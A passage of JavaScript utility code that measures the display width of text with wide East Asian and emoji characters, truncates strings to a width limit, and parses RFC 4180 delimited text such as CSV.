    || (cp >= 0xA960 && cp <= 0xA97F) || (cp >= 0xAC00 && cp <= 0xD7A3) || (cp >= 0xF900 && cp <= 0xFAFF)
    || (cp >= 0xFE10 && cp <= 0xFE19) || (cp >= 0xFE30 && cp <= 0xFE6F) || (cp >= 0xFF00 && cp <= 0xFF60)
    || (cp >= 0xFFE0 && cp <= 0xFFE6) || (cp >= 0x1F300 && cp <= 0x1F64F) || (cp >= 0x1F680 && cp <= 0x1F6FF)
    || (cp >= 0x1F900 && cp <= 0x1F9FF) || (cp >= 0x20000 && cp <= 0x3FFFD);
}

/** Width of `text` in narrow-character units: 1 per ordinary character, `wide` per wide one. */
export function textUnits(text, wide) {
  let n = 0;
  for (const ch of String(text ?? '')) n += isWideCodePoint(ch.codePointAt(0)) ? wide : 1;
  return n;
}

/** The longest prefix of `text`, in whole code points, whose textUnits fit in `maxUnits`. */
export function sliceUnits(text, maxUnits, wide) {
  let n = 0, out = '';
  for (const ch of String(text ?? '')) {
    const u = isWideCodePoint(ch.codePointAt(0)) ? wide : 1;
    if (n + u > maxUnits) break;
    n += u;
    out += ch;
  }
  return out;
}

/** Parse delimited text (RFC 4180): quoted cells may hold the delimiter, doubled quotes and newlines; CRLF or LF rows;
 *  a leading BOM is dropped. Returns rows of raw cell strings; wholly blank rows are skipped. */
export function parseDelimited(text, delim = ',') {
  const src = String(text || '').replace(/^\uFEFF/, '');
  const rows = [];
  let row = [], cell = '', inQ = false;
  const endRow = () => { row.push(cell); if (row.some((c) => c.trim() !== '')) rows.push(row); row = []; cell = ''; };
  for (let i = 0; i < src.length; i++) {
    const ch = src[i];
    if (inQ) {
      if (ch === '"') { if (src[i + 1] === '"') { cell += '"'; i++; } else inQ = false; }
      else cell += ch;
    } else if (ch === '"' && cell.trim() === '') { cell = ''; inQ = true; }
    else if (ch === delim) { row.push(cell); cell = ''; }
    else if (ch === '\r') { if (src[i + 1] === '\n') i++; endRow(); }
    else if (ch === '\n') endRow();
    else cell += ch;
  }
  if (cell !== '' || row.length) endRow();
  return rows;
}
